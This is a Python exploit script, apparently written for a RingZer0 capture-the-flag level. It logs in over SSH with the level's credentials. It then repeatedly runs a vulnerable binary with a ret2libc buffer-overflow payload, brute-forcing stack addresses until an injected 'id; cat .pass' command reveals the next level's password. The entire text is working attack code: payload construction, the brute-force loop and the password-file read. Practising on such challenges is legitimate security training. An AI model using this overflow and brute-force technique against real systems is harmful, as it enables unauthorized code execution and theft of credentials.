#!/usr/bin/env python3
import paramiko, sys
from pwn import p32
OFFSET=1036; SYSTEM=0xb7e24040; EXIT=0xb7e16990
CMD=b'id; cat /home/level2/.pass #'
py="import sys,subprocess,binascii,os,signal,time;p=binascii.unhexlify(sys.argv[1]);q=subprocess.Popen(['/levels/level1',p],stdout=subprocess.PIPE,stderr=subprocess.PIPE);t=time.time();\nwhile q.poll() is None and time.time()-t<0.3: time.sleep(0.01)\n\nif q.poll() is None: q.kill()\no,e=q.communicate();sys.stdout.write(repr(o)+'\\n'+repr(e)+'\\n')"
q=lambda s:"'"+s.replace("'","'\\''")+"'"
def pay(arg):
 b=CMD+b'A'*(OFFSET-len(CMD))+p32(SYSTEM)+p32(EXIT)+p32(arg)
 if b'\0' in b or b'\n' in b: return None
 return b.hex()
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('challenges.ringzer0ctf.com',port=10080,username='level1',password='level1',timeout=12)
# Search whole stack page range likely for Python Popen child
for idx,a in enumerate(range(0xbffdf000,0xc0000000,0x20)):
    hx=pay(a)
    if not hx: continue
    stdin, stdout, stderr=c.exec_command("/usr/bin/python2 -c %s %s 2>/dev/null"%(q(py),hx), timeout=3)
    out=stdout.read().decode('latin-1','replace')
    if 'uid=' in out or 'level2' in out or 'No such' in out or '.pass' in out:
        print('CAND',hex(a),out[:500])
        if 'uid=' in out or 'level2' in out:
            break
    if idx%256==0: print('tried',idx,hex(a))
c.close()
